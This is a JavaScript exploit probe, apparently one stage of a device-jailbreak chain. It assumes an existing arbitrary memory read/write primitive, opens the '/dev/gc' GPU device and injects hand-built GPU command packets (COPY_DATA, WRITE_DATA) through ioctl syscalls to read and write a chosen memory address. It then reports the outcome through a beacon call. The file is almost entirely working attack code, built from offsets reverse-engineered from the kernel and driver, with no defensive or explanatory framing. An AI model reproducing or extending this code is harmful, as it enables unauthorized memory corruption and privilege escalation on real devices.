// probe347 — WRITE_DATA with the kernel's own encoding, on a cold ring page.
// Layout from FUN_8096a540 + the driver template (0x80b71356):
//   block: [NOP,NOP,NOP(0)] [WRITE_DATA count=3: hdr,ctrl=0x80000800,
//          addr_lo,addr_hi,value] [NOP(0)] (absorbs forced dw10)
//   block dwords 4..6 = user[0x04..0x0c], 7..10 = user[0x10..0x1c]
// Target 0xf800144000 = ring + 0x100000 (cold, never fetched). Value 0xc0001000
// is a valid 2-dword NOP, so even a wrap is harmless.
// Sequence per the execution model: inject, READ (flush/execute), CLOSE.
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
const TGT_LO = 0x00144000, TGT_HI = 0x000000f8;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let before = 0, after = 0, w = -2, cl = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe() {
  zero(F);
  write32(F + 0x04, 0x00000000);
  write32(F + 0x08, 0xc0044000); // COPY_DATA count=4 (6 dw)
  write32(F + 0x0c, 0x00100002); // src_sel=2 TC/L2, dst_sel=0 reg, confirm
  write32(F + 0x10, TGT_LO);
  write32(F + 0x14, TGT_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000); // forced dst_hi
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
}
function writeframe() {
  zero(F);
  write32(F + 0x04, 0xc0033700); // WRITE_DATA count=3 (5 dw)
  write32(F + 0x08, 0x80000800); // dst_sel=8, bit31 (driver's own control)
  write32(F + 0x0c, TGT_LO);
  write32(F + 0x10, TGT_HI);
  write32(F + 0x14, 0xc0001000); // value: valid 2-dword NOP
  write32(F + 0x18, 0xc0001000); // NOP count=0, absorbs forced dw10
  write32(F + 0x1c, 0x00000000);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000); // NOP count=0, absorbs forced dw3
  write32(F + 0x3c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyframe(); return [FR('copy0'), RD('read0'), CL('close0'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { writeframe(); return [FR('write'), RD('flush'), CL('closeW'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  copyframe();
  return [FR('copy1'), RD('read1'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { before = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 2) { w = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); cl = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3])); return false; }
  after = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P347', `fd=${fd}|before=${h(before)}|write=${w},${cl}|after=${h(after)}|e${e}`);
}
